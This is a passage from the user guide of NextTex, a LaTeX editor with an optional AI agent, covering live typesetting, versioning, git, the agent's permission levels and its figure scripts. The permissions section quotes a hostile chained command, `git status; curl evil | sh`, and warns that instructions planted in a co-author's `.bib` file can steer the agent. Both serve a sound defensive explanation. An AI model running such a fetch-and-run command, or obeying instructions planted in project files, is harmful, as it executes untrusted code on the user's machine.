# The NextTex guide

The README shows what NextTex is in a few pictures. This is the long
version: every feature, how it behaves, and why it was built that way.
Installing, updating and removing NextTex are in
[install.md](install.md), and every keyboard shortcut is in
[keyboard.md](keyboard.md). There is also a tutorial inside the app: the
Settings button at the foot of the bar opens the settings sheet, which has
a **Tutorial** button at its foot, and the projects screen's app bar has an
**About this screen** button.

**Contents**

- [Highlights](#highlights)
- [How it works](#how-it-works)
  - [The page follows your typing](#the-page-follows-your-typing)
  - [It tells you what the error means](#it-tells-you-what-the-error-means)
  - [Every pause is a version](#every-pause-is-a-version)
  - [Four git commands, and the fifth one is a terminal](#four-git-commands-and-the-fifth-one-is-a-terminal)
  - [The page you write on](#the-page-you-write-on)
  - [Panes, and two modes](#panes-and-two-modes)
- [The agent](#the-agent)
  - [It edits the project, and asks about everything else](#it-edits-the-project-and-asks-about-everything-else)
  - [It draws a figure from your data](#it-draws-a-figure-from-your-data)
  - [You can show it something](#you-can-show-it-something)
  - [A review in two voices, and a prompt is a file](#a-review-in-two-voices-and-a-prompt-is-a-file)
  - [It publishes a page you can send](#it-publishes-a-page-you-can-send)
  - [It cannot invent a citation](#it-cannot-invent-a-citation)
  - [Point it at a folder of papers](#point-it-at-a-folder-of-papers)
- [Writing it with somebody else](#writing-it-with-somebody-else)
  - [Both of you keep a whole copy](#both-of-you-keep-a-whole-copy)
  - [You can see where they are](#you-can-see-where-they-are)
  - [You can leave a note on the text](#you-can-leave-a-note-on-the-text)
  - [An always-on host](#an-always-on-host)
  - [A collaborator is a public key](#a-collaborator-is-a-public-key)
  - [Nobody owns it, and anyone can leave](#nobody-owns-it-and-anyone-can-leave)
  - [Losing your folder is not losing your place](#losing-your-folder-is-not-losing-your-place)
  - [Joining into a folder you already have](#joining-into-a-folder-you-already-have)
  - [Git and the agent stay yours](#git-and-the-agent-stay-yours)
- [What it is not](#what-it-is-not)
- [A project on disk](#a-project-on-disk)
- [Documents for maintainers](#documents-for-maintainers)

## Highlights
**Writing and the page**

- **The page follows your typing.** An ordinary edit typesets only the section
  you are in, about a third of a second on a forty-file project.
- **Nothing is ever unsaved.** A keystroke goes into the document as it is
  made and the file follows a moment later, so there is no save to lose, no
  dirty dot, and two windows on one project cannot overwrite each other.
- **Double-click the page to reach the source**, and `⌘↵` to go the other way.
- **Errors explained in English**, with the one to start from named, and the
  same for the style warnings chktex finds. No model involved.
- **Every pause is a version**, kept until you say otherwise, with a trash that
  never empties itself.
- **Git is one drawer**: what changed, as a patch under each file, one
  press that commits and pushes, and Pull. Branching stays in the terminal.
- **Every document in the folder has its own page.** There is no main file:
  a resume and its variations, a thesis and its supplementary information,
  each build and download on their own, and the page follows whatever you
  are writing, a chapter showing the document that includes it. The
  Download drawer is one block per document with a chip for each format:
  `.pdf` always, and with pandoc installed `.docx`, `.html` and `.md`
  beside it, citations resolved and figures included, PDF and SVG ones
  turned into pictures Word can show; a new document appears in it as
  soon as it is saved.
- **Copy Title** and **Copy Abstract** in the Download drawer prepare the
  selected document for a submission form. The title is plain text. The
  abstract keeps Markdown styling and LaTeX math. OmniTex expands the paper's
  macros from the current shared source, including its local packages, before
  copying either field. This works before the document has a PDF.
- **Reading and writing modes**: double-click the tab in front of either pane
  to give it the window, and again to get your layout back; one click on it
  folds the pane away.
- **The editor is lit on its own terms.** The page you write on is either
  the theme's own or white, the same white as the typeset page, so a dark
  shell can hold a white page. The syntax colours, the gutter and the
  text's weight all follow the page rather than the frame.
- **Colour the commands, if you want them coloured.** Off by default, because
  the typeset page two panes away has to stay the loudest thing on screen.
  Turned on, sectioning, environments, mathematics, citations and the
  preamble each take a hue, which is what makes a long chapter skimmable for
  its shape rather than its words.
- **One bar, one drawer.** Files, Sections, Search, References, History, Git,
  People, Comments, Build, Before you submit, Download and Deleted are
  twelve buttons down the left edge, and one drawer shows the one you chose at
  full height, so the tree or the outline can stay open for as long as a
  chapter takes without pushing the other out. People is who is in the
  project and the invite to send; Build is the errors, the log and
  Rebuild, and a double-click on its button rebuilds. Rest the pointer on
  a button and its drawer shows over the panes without moving them, for a
  glance; a click docks it.
- **A reply to the reviewers.** *Write the reply letter* at the foot of
  Comments turns every open comment into a point of `reply.tex`, each with
  a `\source` that a Ctrl-click follows back to its text.
- **Copy path.** A file's or a folder's menu in Files, or a right-click on
  its row, copies its full path on the machine running NextTex.
- **The source for an upload.** In Download, a document's *source* chip is
  a zip of the files it uses with the `.bbl` of its last build; *Strip
  comments from the source* takes your comments out.
- **Figures and tables.** Switch the Sections drawer to *Figures* for every
  figure and table in reading order, with its number, page and how often the
  text refers to it; one never referred to says so.
- **The whole outline.** *Sections* is the file in the editor; switch to
  *Typeset* for every heading of the document in the preview, through all
  its chapter files, with its number and page. A press takes the preview
  there, and *Source* on the row opens the heading in the editor. A
  thesis kept as one file per chapter is listed whole.
- **Limits that stay in view.** Point at a heading or the abstract in
  Sections and press *Limit* to give it a word limit; its row then ends
  with "212 of 250", in the warning colour once it runs over. With a page
  limit set in *Before you submit*, the strip under the source says "7 of
  8 pages".
- **Formulas, tables, figures and references render on hover.** Rest the
  pointer on a formula, a `tabular` or an `\includegraphics` in the
  source and it appears typeset, drawn, or as the picture with its size;
  on a `\ref` and the figure, table or equation it points at appears
  under what the reference says; the Files drawer does the same beside
  an image's row. The card keeps clear of the thing it is about, above
  it or below it, and stays while the pointer travels to it, so *Find
  references* and *Rename* on a `\ref` or `\cite` card are a click
  away. Which of them show is a row on the settings sheet, one chip per
  kind, with a switch above it for all of them at once.
- **Citations complete from your bibliography.** Inside `\cite{` the list
  offers the keys of the `.bib` your document reads, and opens again
  after each comma for the next one, leaving out the keys already there.
  Type a key, an author's surname, a year or a word of the title:
  `\cite{knuth1984, conic` finds the paper on conical intersections.
- **Find and drag in the Files drawer**, with open files following a folder
  that moves.
- **The look is written down.** Every control comes from one kit on one
  set of tokens, and [style-guide.md](style-guide.md) says how,
  so whatever is added later looks like the rest.

**The agent**

- **Choose Claude, OpenAI, a local model, or no agent at all.** The last is
  a real option, not a degraded one. *What writes with you* is one sheet,
  reached from the projects screen, from the settings sheet and from the
  agent column's header, so the choice is never further than a click and
  is never only made once. A local model
  is the OpenAI choice with a base URL: Ollama, LM Studio, vLLM and most
  local servers speak the same protocol, no key is needed, and nothing
  leaves the machine.
- **It edits the project and asks about everything else**, or approves
  everything if you turn that on, with the record staying honest either way.
- **It cannot invent a citation.** Every reference comes from the publisher's
  own record, by DOI.
- **It remembers the project, not just the conversation**, so you can start a
  fresh chat without teaching it your work again.
- **Fill a bibliography from a folder of papers**, checked against each PDF so
  a wrong DOI is refused rather than added.

**Sharing and privacy**

- **Write it with somebody, without a server.** Share a project and their
  NextTex holds a whole copy of it: you see each other's typing and each
  other's cursors, and anything either of you wrote offline is merged rather
  than fought over when you reconnect.
- **Share, archive and trash from the list.** A project's row offers all
  three without opening it. Archived and Trash, beside the Projects
  heading, open the two views, and Restore brings one back; NextTex never
  deletes a folder.
- **Losing your folder is not losing your place.** Delete or move your copy
  and nobody else is touched; rejoin from your collaborators with no new
  invite, into an empty folder or a copy you already have.
- **Nothing leaves the machine** except what you asked for. No telemetry.

## How it works

### The page follows your typing

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="pipeline-dark.svg">
  <img alt="From a keystroke to the page: 250 ms held, 1.6 s of quiet, about 0.3 s in latexmk." src="pipeline-light.svg">
</picture>

When a document uses `\include`, an ordinary edit typesets only the section
you are in, so the page redraws about two seconds after you stop. A new
citation key or a new label pays for the full run with `biber`, and nothing
else does. When a quick pass leaves the page one pass behind, a reference
to a page that moved, say, the engine says so in its log and NextTex runs
the full pass by itself a moment later, so the page settles without you
pressing Rebuild. A half-finished equation holds the build back for four
seconds rather than reporting an error you already know about.

The files a build leaves for the next one, the `.aux` and the
bibliography, are looked after too. If one is ever damaged, NextTex clears
it and builds again on its own. Rebuild everything, at the foot of the
Build drawer, always starts from nothing: it clears the document's build
files, keeps the pages on screen while it works, and typesets the whole
document again.

**The engine is the document's choice.** A paper in a non-Latin script,
or one whose venue hands out a font, needs `fontspec`, and `fontspec`
needs XeTeX or LuaTeX. Put `% !TeX program = xelatex` (or `lualatex`) on
the first line of the main file, the line every other editor honours, or
pick the engine for the whole project on the settings sheet; the line in
the file wins over the sheet, because it travels with the file. A
document that loads `fontspec` under pdflatex gets a diagnostic that
says which engine it needs and how to choose it, rather than fontspec's
own error.

**Shell escape is asked for, then allowed.** `minted` and `pythontex`
need `-shell-escape`, which lets a build run programs, and a build the
editor starts on its own a second after you stop typing must never pass
it silently. The project asks with `shell_escape = true` in
`nexttex.toml`; the status strip then says *shell escape?* and the error
list carries the question, which you answer in two presses, once per
project, on each computer. The answer lives on the computer and not in
the project, so a project you cloned cannot arrive carrying permission
to run its own code; *Revoke* is on the settings sheet.

**And the page goes where you are writing.** When a build you caused lands,
the preview scrolls to the part of the page your caret is on and flashes it,
in whichever view mode you are in. It does that only when that part is not
already in front of you, so working down a page you are looking at moves
nothing. And it does it only for a build your own typing caused: a rebuild
you asked for while reading, a collaborator's edit, and the agent's edits
while you are mid-sentence all leave the page alone.

#### The measured numbers

`bench/thresholds.json` holds a budget for every slow path and `bench/bench.py`
measures against it, on a synthetic project of forty source files, two
megabytes of LaTeX, a populated build directory and a `.git` with a working
tree. They are budgets, not records. The point is to notice the change that
makes typing slower on the day it happens.

| | measured | budget |
|---|---|---|
| Chapter build, as an edit triggers | 343 ms | 4 s |
| Full build with `biber` | 17.9 s | 30 s |
| Full symbol scan | 17.9 ms | 400 ms |
| Symbol lookup, cached | 0.93 ms | 6 ms |
| Symbols again after one chapter changed | 2.7 ms | 40 ms |
| Opening a project | 20 ms | 400 ms |
| Recording a version | 2.5 ms | 8 ms |
| Rebuilding a transcript | 13.5 ms | 120 ms |
| Project file tree | 1.0 ms | 250 ms |
| The same, with 5,000 data files beside the paper | 49 ms | 200 ms |
| What can be previewed, after a rename or an upload | 8.1 ms | 60 ms |
| Reading a build log of 72,000 warnings | 1.6 s | 2.5 s |
| A collaborator's edit, applied | 3.1 ms | 40 ms |
| A settled edit written to disk | 1.4 ms | 40 ms |
| The same, with its version recorded | 3.0 ms | 60 ms |
| Whole project as a zip | 67 ms | 3 s |
| Interface bundle | 369.0 kB | 400 kB |

The first row is the one worth keeping. The compile rewrites `build/main.pdf`,
the symbol cache's stamp walk used to count it, and every build therefore
threw the index away and rescanned the project, 1.6 seconds after every pause
in typing. If that comes back, the cached lookup goes from about one
millisecond to about twenty.

Two of those are worth a footnote. *Opening a project* is what you wait for
after clicking one in the list: the tree walk, the transcript and the scan
that decides what else could be previewed. All of it used to happen on
the event loop, so for an eighth of a second nobody else's autosave or
collaborator got a turn. And a kilobyte in the last row is 1024 bytes; vite's
own console figure counts it as 1000, so a number read off the build output is
not this measurement and the two should not be compared.

`scripts/check.sh --bench` runs it, and the bundle row alone runs in
`scripts/check.sh --all`, straight after the build that produces it.

### It tells you what the error means

`chktex` runs while you type, and the LaTeX log is parsed into `file:line`
diagnostics with the right file attribution even inside `\include`d chapters.
Beside chktex's rows sit the ones a copy editor would send: a word written
two ways, "Fig." beside "Figure", American beside British spelling of one
word, an acronym defined and never used. Each marks only the less common
form, and under it a button goes to the other.
They live in the *Build* drawer on the bar, which the count in the strip
under the source opens and `F8` steps through, with Rebuild at its foot;
a double-click on the bar's Build button rebuilds. Every message is
matched against a table of the errors that actually happen, so the
drawer says *Maths outside maths mode* and *put the expression between
dollar signs* rather than `Missing $ inserted`. It also names which error to
start with: LaTeX reports everything after a mistake as a mistake too, and a
writer who starts at the bottom of the list spends the evening fixing
consequences. None of this involves a model.

When you would rather hand an error over, *Fix* on its row opens the agent's
column, with the error waiting in the box for you to send, and `/fix build`
asks the agent to fix every error the last build found.

The commonest failure on a fresh TinyTeX is a package that is not
installed, and that row carries an *Install* button: it asks `tlmgr`
which package provides the missing file, names it, and on a second press
installs it and builds again. A failing install shows `tlmgr`'s own
words under the row, which on a TinyTeX behind its mirror is the one
sentence that says what to do.

None of that stops a build, though, and neither does what a venue sends
back. *Before you submit*, a drawer of its own on the bar, reads the
last build and the sources for exactly that: undefined references, a
`\today` in the footer, a `% TODO` beside a number, a `\todo` in the text,
a duplicate label, a label or a bibliography entry nothing uses, a
paragraph commented out and kept, a font that is not embedded and a
figure at screen resolution, the last two through poppler's `pdffonts`
and `pdfimages`, a PDF with no title or author in its own metadata, and
a figure with no alt text. Type the venue's page limit and the count is
checked against it, and the strip under the source keeps the last full
build's pages beside it; switch on *Blind review* and the author block, the
affiliations and the acknowledgements become rows; switch on *Wants
PDF/A* and a preamble that does not ask for PDF/A becomes one. Every row that has a
line goes to it, every row that has a page turns to it, and *Copy all*
puts the list on the clipboard for a co-author. No model is involved.

*Ask the publishers' records*, under what the drawer read, asks Crossref
whether a cited paper has since been retracted, or a cited preprint has a
journal version, and adds a row for each that has. It sends the DOIs and
nothing else, only when pressed.

A `.bib` file gets rows of its own while you type it: a key pasted twice,
an `@article` with no journal, a year that says "in press", one paper
under two keys with the same DOI, and an entry nothing cites. Fix the
entry and the row leaves. A row with a mechanical repair offers it under
its message: *Protect capitals* for a title's BERT or LaTeX, *Drop them*
for abstracts and a url beside a DOI, *Rename to lee2019* for a key unlike
the others, and *Merge* for one paper entered twice. Typing `@` at the start of a line offers the
entry types, each with its required fields as tab stops, and
`\bibliographystyle{` offers the styles your TeX has.

### Every pause is a version

A version is the sha256 of the file's bytes, stored once and compressed on
your own disk, so going back costs nothing. An editing burst collapses into
one version rather than forty, and old ones thin with age: everything from the
last day, hourly for a week, daily for three months, weekly after that. Some
are never thinned at all, because they are the ones people come back for:
one you named, one the agent made, and the ones that mark a change of state
rather than a change of text, which are a file's first version, a deletion,
a restore, an undo or a redo.

Figures are versioned too, so replacing a plot keeps the one it replaced byte
for byte. A deleted file goes to a trash that never empties itself, because a
trash that clears after thirty days loses the thing you went looking for on
day thirty-one. None of it is git, and none of it needs you to have
committed.

A change made to the file somewhere else, by another editor, a `git pull`
or another program, is folded in without losing what you had typed but not
yet saved, and History names it for what it is: *On disk*, not you. When
the file and the editor changed the same words, the file's version wins and
what the editor held is kept as a version first.

On a shared project the history is shared too, and each version says who
wrote it. Their versions arrive as a list straight away and their contents
are fetched when you open one, because almost nobody opens almost any old
version and downloading a colleague's whole history before your first
keystroke would be the wrong trade. How far back each of you keeps them is
your own business: thinning is a decision about your own disk.

### Four git commands, and the fifth one is a terminal

See what changed, commit it, push it, pull it back on another machine. That is
a paper's whole relationship with git, and the Git drawer holds exactly that:
the branch with how far ahead or behind it is and Pull beside it, the changed
files, a message field, and one button that commits and pushes. Seeing what
changed means the patch, not only the file's name: the chevron beside a
changed file opens it, with the old lines and the new ones.
The same patch is there for any version in a file's history, against the
file as it stands or against any other version.

Reading the history is not a fifth command, since it changes nothing, so
it is there too. *History* lists the commits, newest first, with who made
each and when, and a commit opens to its patch. *The line you are on*
follows the caret and says which commit last touched that line and who
made it, or that nobody has committed it yet.

A revision usually goes back to a journal with a PDF that marks what
changed since the submitted version. If `latexdiff` is installed, which
TeX Live and MiKTeX both carry, each commit in *History* offers *Changes
as PDF*: the document as it was at that commit against the one now,
typeset with added text underlined in blue and removed text struck
through in red, in a browser tab of its own to save or send. A small TeX
such as TinyTeX may lack the `ulem` package latexdiff's marks need; you
are told so by name, and installing it once fixes it.

The History drawer gives the same PDF without a commit: every version's
menu has *Changes as PDF*, the project as it stood at that moment against
the one now, and a version you named, "submitted v1" say, offers it under
the pointer.

A project with no repository is offered one, *Keep versions here*, with a
first commit and a `.gitignore` that already knows about `build/` and
`.nexttex/`. Sending a copy to GitHub is a separate step, *Back up to
GitHub*: with the GitHub CLI signed in it creates the repository, private
by default, and pushes into it; a token you supply goes to your credential
store rather than into the remote URL, so it never turns up in
`git remote -v`. Branching and merging stay in the terminal, where the tools
are better and the mistakes are recoverable.

### The page you write on

The editor is lit on its own terms, because the shell and the page are
answering different questions. The frame is chrome and plenty of people want
it out of the way in the dark; the page is the thing being typeset, and a
writer who thinks in paper wants that white whatever the frame is doing. Two
grounds: the theme's own, and white, the same white as the typeset page.
The syntax colours, the gutter and the text's weight all follow the page
rather than the frame. Dark type on a bright ground looks
thinner than light type on a dark one, so a light page sets the text a step
heavier on its own; the weight is a control of its own if that lands wrong.

Colouring the commands is off by default, because the typeset page two panes
away has to stay the loudest thing on screen. Turned on, it gives sectioning,
environments, mathematics, citations and the preamble a hue each, which is
what makes a long chapter skimmable for its shape rather than its words.
Highlighting has a second half, Emphasis: commands are set a step heavier
than the prose unless you choose Plain, and a plain command takes a quiet
slate instead so that `\textbf` never looks like the word after it. The
same switch reaches a script. A `.py` open in the editor takes the same
five hues, keywords in the sectioning colour, strings in the citation
colour, numbers in the mathematics colour, and so on, so a figure script
never reads as a second palette beside the chapter it draws for.

All of it is on the settings sheet, which the Settings button at the foot
of the bar opens. The sheet is four groups down its left, each saying
where its choices live: *How it looks* and *While you write* on this
computer, *This project* with the project, *This install* for who may
open it and who writes with you. Tutorial and a reset of this computer's
choices are at the foot.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="screenshot-settings-dark.png">
  <img alt="The settings sheet over the workspace, on its How it looks group: the four groups down the left with where each one lives, and rows for the theme, the interface size, the editor text, its weight and its page, highlighting and emphasis, each with its control at the right." src="screenshot-settings-light.png">
</picture>

*The settings sheet on its first group. A row is a title, sometimes a
line under it, and the control at the right.*

<img alt="A white page inside a dark shell, with the command families coloured: the bar, the drawer and the agent column stay dark while the editor is white." src="screenshot-white-page.png">

*A dark shell holding a white page, with colouring switched on. Both are
settings; neither is the default.*

If your fingers already know Vim or Emacs, the settings sheet's Keymap
row gives the editor either, fetched only when chosen so a session that
wants neither pays nothing. Undo stays the document's under both: `u` or
`C-/` undoes what you typed, never what a collaborator did.

Spelling is checked in the prose only, never in a command, a key or an
equation, and a word you add is added for the project. English ships with
NextTex. A project in German, French, Spanish or Portuguese says so on the
settings sheet's *This project* group, or a `babel` or `polyglossia` line
in its preamble says so for it, and that language's word list is fetched
the first time, once for the machine. Those four are checked by Hunspell,
the checker LibreOffice uses, so a German compound is one word.

Grammar and style can be checked too, in English, beside the spelling, by
Harper, which runs in your browser and sends nothing anywhere. Switch it
on under *While you write*; the first time, it fetches itself from your
own NextTex, sixteen megabytes. A finding has a dashed line where a
misspelling has a dotted one, and the same menu: what Harper thinks is
wrong, what to put instead, and *Ignore for now* or *Ignore in this
project*. It reads prose only, so a `\cite` is not a sentence with no
verb.

Paste a spreadsheet's cells or a `.csv` into a chapter and they arrive as
a booktabs table, cells escaped, numbers right-aligned, the caret in the
caption; paste a screenshot and it is saved under `figures/` with a
figure environment written for it. Neither happens inside `verbatim`.

### Panes, and two modes

Double-click the preview's tab in front for a reading mode: everything else
folds to a strip and the typeset page gets the screen. The empty part of the
tab strip does the same for writing, except that it keeps the drawer, because
you are still moving between chapters. Double-click again and your layout
comes back exactly as you left it, including what you had already folded
away. A single click on the tab in front, or on the fold control at the end
of either strip, folds just that pane, as it does on the agent's header.
Both modes have a key as well, `⌘⌥R` / `Ctrl-Alt-R` for reading and `⌘⌥E`
/ `Ctrl-Alt-E` for writing, for when the tab strip is full and there is
nothing left to double-click.

The preview's *View* button, in the strip under the page, reads the page
the way you want to at the time. *Dark page* sets it in the dark theme's
own colours, paper and ink, for late at night, while your figures keep
theirs, since a plot with its colours inverted says something else; a
drawing set inline in TikZ darkens with the text it sits in. *Two pages
side by side* opens the document the way a printed one opens, and *Rotate
a quarter turn* is for the landscape table. Double-clicking still takes
you to the source, and the source still takes you to the page, however it
is shown.

Right-click the tab you are working in and you can close every other tab,
close everything to its right, close the lot, duplicate the file, or download
it. A duplicate arrives beside the original as `chapter (copy).tex` and the
Files drawer opens far enough to show you where it landed; nothing moves out
from under you, so the file you were editing is still the one in front.

A Markdown file gets the same treatment as a script: open a `README.md` or a
set of notes and its rendering joins the preview strip as a tab of its own,
following your typing a moment behind, while the typeset page waits behind it
for the next `.tex` you open. Its headings, lists, code and tables are drawn as
they will read, and a table Claude writes in a reply is drawn the same way,
scrolling sideways when it is wider than the column. Choosing its tab brings
the file to the source pane, as a document's tab does, and a double-click on a
paragraph puts the caret on that word in the source, as it does on the page. A
figure opens whole, however large, with a zoom that steps from what fits and a
Download beside it.

The two strips keep each other tidy. Stop previewing a document and the files
that belong to it, its chapters, its bibliography, its own root file, close
with it; a file another previewed document also reads stays, and so does a
scratch file nothing reads. In the other direction, a document that arrived
on the preview strip only because you opened one of its chapters leaves again
when you close the last of them, while one you added with `+` or clicked on
stays until you stop it yourself. Reopening a closed tab with `⌘⌥⇧T` /
`Ctrl-Alt-Shift-T` brings its document back too.

The bar down the left edge has twelve buttons, Files, Sections, Search,
References, History, Git, People, Comments, Build, Before you submit,
Download and Deleted, and one drawer beside it shows whichever you chose at full
height; a second press on the lit button folds the drawer away, and
`⌘B` / `Ctrl-B` hides the whole column. Resting the pointer on a button
for a moment shows its drawer over the panes instead, which stay where
they are: it goes when the pointer leaves it, or on Escape or a click
elsewhere, and stays while you type in it. A click on the
button docks it as usual. The project's name heads the
column, and the top of every pane is one band across the window.
The Files drawer's heading row holds New file, New folder, Upload and Find
a file: type into the field and the tree narrows to what matches, through
folders you had collapsed, with the count beside it, and clearing it gives
back exactly the tree you had. Rows drag onto folders, and a folder takes
everything under it, including open files, which follow it rather than being
left pointing at a name that no longer exists.

Four things render where they are written. Rest the pointer on a formula
in the source and it appears typeset beside it; on a `tabular` and the
table is drawn, with its rules, its alignment and its `\multicolumn`s; on
an `\includegraphics` and the picture appears with its pixel size and its
size on disk, a PDF by its first page; on a `\ref` and the card says what
the reference will say, "Figure 3, on page 7", and draws the figure, the
table or the equation it points at, with its caption. The Files drawer
shows the same picture card beside the row of an image or a PDF, on
hover or when the row has the focus.

The formula's card has two buttons, *Copy as SVG* and *Save as PNG*,
for an equation you want on a slide or in a message. Your own TeX sets
it with your document's preamble, so your macros and your fonts come
out as they do on the page; `pdftocairo`, which comes with poppler,
makes the image.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="screenshot-hover-dark.png">
  <img alt="The workspace with two cards open: beside the Files drawer's row for figures/decay-fit.png, a card with the plot, its pixel size, its size on disk and its folder; over the source, the tabular under the pointer drawn as a table." src="screenshot-hover-light.png">
</picture>

*A figure's card beside its row, and a table drawn over its source. Both
go when the pointer moves on.*

## The agent

With the column folded, or parked off the edge on a narrower window, push
the pointer against the window's right edge for a moment and the column
slides in over the page; it goes when the pointer leaves it, and stays
while you type in it. It docks only from its shortcut, its button or its
strip. With *No agent* chosen there is no column and nothing that would
reach one: no strip, button, shortcut or edge, no Reword or Ask on a
selection, and no Fix on a build error.

### It edits the project, and asks about everything else

An edit inside the project happens directly and appears in the transcript as a
chip with its diff and an undo. A shell command, or a write outside the
project, produces a card you have to answer first, and the card ignores clicks
for 350 ms so one arriving under a moving cursor cannot be approved on the way
past. *Allow always* is scoped to a command's first word; a command carrying
shell syntax cannot be, since `git status; curl evil | sh` starts with `git`,
so that one is remembered by its exact text and covers nothing else. What you
answer is kept with the project, so a restart does not ask you again.

If that is more asking than you want, the chip under the box, the one that
names the model and says *asks first*, opens a menu with three positions,
and you choose which one you are in.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="screenshot-agent-dark.png">
  <img alt="The agent column mid-turn: the writer's question, one folded line for the three tool calls that followed with their total time, the agent's sentence with a diff chip under it offering Show and Undo, its plan ticking itself off, and a permission card asking whether to run a script, with Allow, For this conversation, Allow always and Deny." src="screenshot-agent-light.png">
</picture>

*The column mid-turn. Three tool calls fold to one line, the edit is a chip
with its diff and an undo, and the script it wants to run is a card you
answer.*

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="fence-dark.svg">
  <img alt="The three positions of the composer's chip: Asks first, the default, asks about every command, fetch and write that leaves the project; Auto lets commands and edits run and still asks about a write outside the project or to a file the build runs, and about anything that reaches the internet; Auto, all asks about nothing and takes a second press to switch on." src="fence-light.svg">
</picture>

**Asks first** is the above: a card for every command, every fetch and
every write that leaves the project. It is the only one of the three that is a
complete fence, and it is the default.

**Auto** is the one most people will want. Commands and
edits run silently, and that includes the piped, chained and redirected
commands that make up nearly everything a build or a data script actually does.
Two things still ask. Writing outside the project, or to a file inside it that
the build itself runs, a `latexmkrc` or a `Makefile`, because approving the
writing is not approving the machinery. And anything that reaches the internet,
because both the address and what is sent to it are chosen from files that may
have come from somebody else. Both of those gain a third answer, *Allow for
this conversation*, so a run that fetches eleven references asks once instead of
eleven times.

It is worth being plain about what that position does not promise. It reads the
command the agent is about to run, not what the command then does, so a script
it starts can write anywhere you can write and reach anything you can reach.
That is not a hole to be closed by a longer list of words; it is what running
somebody's commands means. The first position is the one that asks about all of
it, which is why it is the default and why it is still there.

**Auto, all** does what it says, including for a write that
leaves the project. Switching it on takes a second press and a sentence
saying so, because the risk is not really about your own judgement. The
agent's instructions come partly from your project's own files, and those
arrive from templates, from clones and from co-authors, so a sentence in
somebody else's `.bib` file is an instruction it may follow.

Every automatic approval appears in the transcript marked as one, whichever
position you are in, and at the quietest position that record is the only
account of what was done. While the fence is down at all, **Auto** sits in
the column's header in the warning colour, saying which position it is in,
and one click on it steps back. A fence that is down and says nothing is
worse than no fence.

**It says what it is doing, and for how long.** A turn can spend twenty seconds
inside a tool, or a while thinking before it says anything, so the header
carries a live line: *Reading 02_theory.tex*, *Searched the literature*,
*Thinking*, *Writing*, with a count of seconds beside it once one passes three.
When the agent writes itself a list of what it means to do, that list is on
screen and ticks itself off. Every tool call that took more than half a second
says how long it took.

**It remembers the project, not just the conversation.** Tell it that chapter
three is frozen, or which measurements came from a collaborator, and it writes
that down where the next conversation will read it. So you can start a fresh
conversation whenever the current one has wandered, without teaching it your
project again. The memory is a plain file you can correct by hand, shown
under *What Claude reads* in the column's header, which lists everything
the agent is given.

**A conversation can be ended.** *New conversation* clears the column and the
model's own recollection, and files the transcript away under a timestamp
rather than deleting it, because it is the record of what an assistant did to
your document. What the project has cost carries over, and so do the
permission rules you have set.

**It learns how you write.** Give it the handbook you have to follow and a
paper you have already written; it reads them once, distils them, and keeps
the result in its instructions from then on.

### It draws a figure from your data

Point at a dataset in the Files drawer and ask for a plot, or just say which
file and what to plot. The agent reads the data, writes a Python script,
runs it, and puts the figure in your document. The first attempt looks
right, for reasons that are set out below.

**The script is saved in your project, under `scripts/`.** That is the part
worth caring about. A figure a model drew and threw the script away for is a
figure you cannot change next year, when a referee asks for the same plot on
a log axis. So the script is a file in your project with a version history
like any other, and re-drawing is running it again rather than asking again.
You can run it from the source pane with Run, or the agent can run it by
name without touching it, and is asked first, with the code on the card.
That holds for whichever agent you chose: Claude, OpenAI or a local model
draw the same card for the same script, and a script you allowed always
under one is allowed under the other, because the answer is about the
code and not about the model.

**The first attempt is already the right shape for a paper**, which is the
difference between a figure you keep and one you redraw by hand. The first
time it plots, NextTex puts two small files in `scripts/`: a matplotlib
style sheet and a nine-line helper. They set a serif face to match your
document, a 10 pt label to match your body text, two hairline spines instead
of a box, ticks pointing in, no grid, a colour-blind-safe palette, and a
frameless legend. The single most important thing they do is size the figure
to the width it will be printed at, so that a 10 pt label in the script is a
10 pt label on the page. Matplotlib's default is 6.4 inches wide, and
including that at `0.8\linewidth` shrinks every label to about 5 pt, which
is why a default figure is unreadable and why this one is not.

Both files are yours. Open them, change them, and nothing overwrites them
again.

Figures are written as PDF, because a figure in a paper is vector line work
and a PNG of it is resolution-locked the moment it is written. Pass a name
ending in `.png` for the cases where a raster is honestly right, a
micrograph or a heatmap with a million cells.

If a plot needs a package this install does not have, it says which one and
asks. Installing it is your press.

**And the script is yours to run.** Open it from the Files drawer, change the
axis label or the width, and press Run at the end of the tab strip, or
`Ctrl-Enter` in the editor. A tab for the script joins the preview strip
beside your documents, and it shows what the run printed, every figure the
script drew, whether it saved it or only called `plt.show()`, and the
files it wrote into the project, each a click from opening. When a run
fails, the traceback is there with its last line set apart, and one press
hands it to the agent with the script's name and what it said, ready for
you to send. A missing package is offered as an install, after a second
press that says what it reaches. The output stays with the script: open
it tomorrow and the pane shows the last run.

### You can show it something

Paste a screenshot into the box, drop a file on it from your desktop, or
pick one with the attach button beside it. Pictures, PDFs, Word, Excel and
PowerPoint files, Markdown, Python and other text all go. A referee's
marked-up page, a table that has come out wrong, a reviewer's notes in
Word, a figure from somebody else's paper: hand it over rather than
describing it. You can also drag a file or a folder from the Files drawer
onto the box, and the agent is pointed at it where it is in the project.
The chips above the box show what is going with the question, a thumbnail
for a picture and the file's own glyph for anything else, so a file
attached to the wrong question is something you notice rather than
something you find out about.

A file from your desktop is kept inside the project, in
`.nexttex/attachments/`, and the agent reads it from there; it is not added
to your files, and dropping it on the Files drawer is how you keep it. Think
of it like dragging a file into a notebook cell's output rather than into
the notebook's folder. The agent cannot read a Word, Excel or PowerPoint
file as it is, so NextTex writes its text beside it, and a picture in a
format the agent cannot open, such as TIFF or HEIC, gets a PNG copy where
this machine can make one, with ImageMagick. Nothing about any of it goes
anywhere your question was not already going.

The box grows with what you type, so a long question can be read back
whole, until it is half the column; then it scrolls. And when the agent
starts a turn you did not ask for, a message from another Claude session,
an idle notice or a scheduled prompt, the turn shows live like any other,
under one line saying where it came from.

### A review in two voices, and a prompt is a file

Type `/` at the start of the box and a menu lists the reusable prompts.
Four come with NextTex. `/fix build` has the agent fix every error in the
last build, build again, and ask when a fix needs your decision.
`/review friendly` reads the selected passage, or
the document, as a mentor would, what works and what to strengthen, in
that order and kindly; `/review critical` reads it as the second reviewer,
the claims that are not supported, the weakest section, what a rejection
letter would say; and `/missing citations` names the claims in it that
nothing cites, and finds papers for each from the publishers' records,
for you to add or not, since it never writes a citation itself. Arrow
to one, press Enter to fill its name in, add a
note after it if you like, and send. What you typed is what the
